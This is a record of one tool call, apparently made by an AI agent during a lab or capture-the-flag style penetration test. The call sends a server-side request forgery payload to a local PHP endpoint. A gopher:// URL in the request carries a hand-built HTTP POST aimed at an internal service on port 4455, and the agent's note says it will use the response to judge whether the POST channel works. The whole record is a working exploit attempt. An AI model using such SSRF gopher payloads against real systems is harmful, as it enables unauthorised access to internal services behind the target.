# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 回显 gopher 发包结果或协议不支持报错则据此判定 POST 通道可行性","directly_call_identifier":"ssrf_gopher_post_sku_process","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=gopher://127.0.0.1:4455/_POST%20/sku_process%20HTTP/1.1%0d%0aHost:%20127.0.0.1:4455%0d%0aContent-Type:%20application/x-www-form-urlencoded%0d%0aContent-Length:%2013%0d%0a%0d%0adata=VAL456%0d%0a","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

